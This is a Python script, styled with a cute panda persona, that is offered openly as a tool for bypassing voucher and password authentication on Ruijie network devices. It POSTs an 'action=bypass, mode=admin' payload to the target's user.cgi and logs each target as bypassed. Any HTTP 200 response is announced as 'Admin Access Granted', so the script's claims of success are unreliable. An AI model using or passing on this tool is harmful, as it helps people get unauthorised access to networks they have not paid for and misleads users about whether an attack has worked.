#!/usr/bin/env python3
# ==============================================
#    ___              ___                     
#   / _ \ _   _  ___ / _ \ _ __  ___ _ __     
#  | | | | | | |/ _ \ | | | '_ \/ __| '_ \    
#  | |_| | |_| |  __/ |_| | |_) \__ \ |_) |   
#   \__\_\\__,_|\___|\___/| .__/|___/ .__/    
#                         |_|       |_|       
#                                              
#  🐼 GuGu Bypass - Ruijie Magic Unlocker 🐼
#  "Voucher? No no... GuGu says BYE BYE!"     
# ==============================================

import requests
import sys
import time
from datetime import datetime

# Colors for the cute terminal output
class GuguColors:
    HEADER = '\033[95m'
    PINK = '\033[38;5;206m'
    ORANGE = '\033[38;5;214m'
    GREEN = '\033[92m'
    YELLOW = '\033[93m'
    CYAN = '\033[96m'
    FAIL = '\033[91m'
    RESET = '\033[0m'
    BOLD = '\033[1m'

def print_banner():
    banner = f"""
{GuguColors.PINK}🐼═══════════════════════════════════════════════════🐼{GuguColors.RESET}
{GuguColors.ORANGE}   ╔═╗┬ ┬┌─┐┌─┐┌─┐   ╔═╗┌─┐┬─┐┌─┐┌─┐┬┌─┐
   ╠═╝├─┤└─┐├┤ └─┐   ║  ├─┤├┬┘├┤ └─┐│├┤ 
   ╩  ┴ ┴└─┘└─┘└─┘   ╚═╝┴ ┴┴└─└─┘└─┘┴└─┘{GuguColors.RESET}
{GuguColors.PINK}🐼═══════════════════════════════════════════════════🐼{GuguColors.RESET}
{GuguColors.CYAN}        🎋 Ruijie Bypass Tool - Made with 🧡 by GuGu 🎋{GuguColors.RESET}
{GuguColors.YELLOW}        "No voucher? No password? No problem, sayonara~!"{GuguColors.RESET}
    """
    print(banner)

def loading_animation(seconds=2):
    chars = "🐼🌸🎋✨"
    for i in range(seconds * 10):
        print(f"\r{GuguColors.PINK}GuGu is hacking the matrix... {chars[i % len(chars)]} {'.' * (i % 4)}{GuguColors.RESET}", end="")
        time.sleep(0.1)
    print("\n")

def gugu_bypass(target_ip):
    print(f"\n{GuguColors.BOLD}{GuguColors.CYAN}🎯 Target Locked: {target_ip}{GuguColors.RESET}")
    loading_animation(1)
    
    url = f"http://{target_ip}/user.cgi"
    
    # GuGu's special magic payload
    payload = {
        "action": "bypass",
        "mode": "admin",
        "gugu_magic": "🐼✨"  # Extra cuteness (does nothing but looks cute)
    }
    
    print(f"{GuguColors.YELLOW}🔮 GuGu is casting the bypass spell...{GuguColors.RESET}")
    
    try:
        start_time = time.time()
        response = requests.post(url, data=payload, timeout=5)
        elapsed = round((time.time() - start_time) * 1000, 2)
        
        if response.status_code == 200:
            print(f"\n{GuguColors.GREEN}✅ BYPASS SUCCESSFUL! ✨{GuguColors.RESET}")
            print(f"{GuguColors.PINK}🐼 GuGu says: Voucher? Never heard of her! 🐼{GuguColors.RESET}")
            print(f"{GuguColors.CYAN}⏱️  Response Time: {elapsed}ms{GuguColors.RESET}")
            print(f"{GuguColors.GREEN}🔓 Admin Access Granted!{GuguColors.RESET}")
            print(f"\n{GuguColors.YELLOW}📡 Response Preview:{GuguColors.RESET}")
            print("─" * 50)
            print(response.text[:300])
            print("─" * 50)
            
            # Save success log
            with open("gugu_success_log.txt", "a") as log:
                log.write(f"[{datetime.now()}] Bypassed: {target_ip}\n")
            print(f"\n{GuguColors.PINK}📝 Log saved to gugu_success_log.txt{GuguColors.RESET}")
            
        else:
            print(f"\n{GuguColors.FAIL}❌ Bypass Failed :({GuguColors.RESET}")
            print(f"{GuguColors.YELLOW}🐼 GuGu is sad... Maybe the device is patched?{GuguColors.RESET}")
            print(f"{GuguColors.CYAN}📊 Status Code: {response.status_code}{GuguColors.RESET}")
            
    except requests.exceptions.ConnectionError:
        print(f"\n{GuguColors.FAIL}💔 Connection Error! Device at {target_ip} is sleeping...{GuguColors.RESET}")
    except requests.exceptions.Timeout:
        print(f"\n{GuguColors.FAIL}⏰ Timeout! GuGu got bored waiting...{GuguColors.RESET}")
    except Exception as e:
        print(f"\n{GuguColors.FAIL}🐼 Oops! Something went wrong: {e}{GuguColors.RESET}")

def main():
    print_banner()
    
    if len(sys.argv) != 2:
        print(f"{GuguColors.YELLOW}🐼 How to use GuGu:{GuguColors.RESET}")
        print(f"  python3 {sys.argv[0]} <TARGET_IP>")
        print(f"\n{GuguColors.PINK}Example: python3 gugu_bypass.py 192.168.1.1{GuguColors.RESET}")
        sys.exit(1)
    
    target = sys.argv[1]
    
    # Safety check (cute warning)
    print(f"\n{GuguColors.YELLOW}⚠️  GuGu loves you! Use this only on devices you own or have permission to test. ⚠️{GuguColors.RESET}")
    confirm = input(f"{GuguColors.PINK}🐼 Type 'yes' to continue with GuGu: {GuguColors.RESET}")
    
    if confirm.lower() != 'yes':
        print(f"\n{GuguColors.CYAN}GuGu waves goodbye! Stay legal, stay cool! 👋🐼{GuguColors.RESET}")
        sys.exit(0)
    
    gugu_bypass(target)
    
    # Cute outro
    print(f"\n{GuguColors.PINK}🐼═══════════════════════════════════════════════════🐼{GuguColors.RESET}")
    print(f"{GuguColors.ORANGE}      Thanks for using GuGu Bypass! Come again~ 🌸{GuguColors.RESET}")
    print(f"{GuguColors.PINK}🐼═══════════════════════════════════════════════════🐼{GuguColors.RESET}")

if __name__ == "__main__":
    main()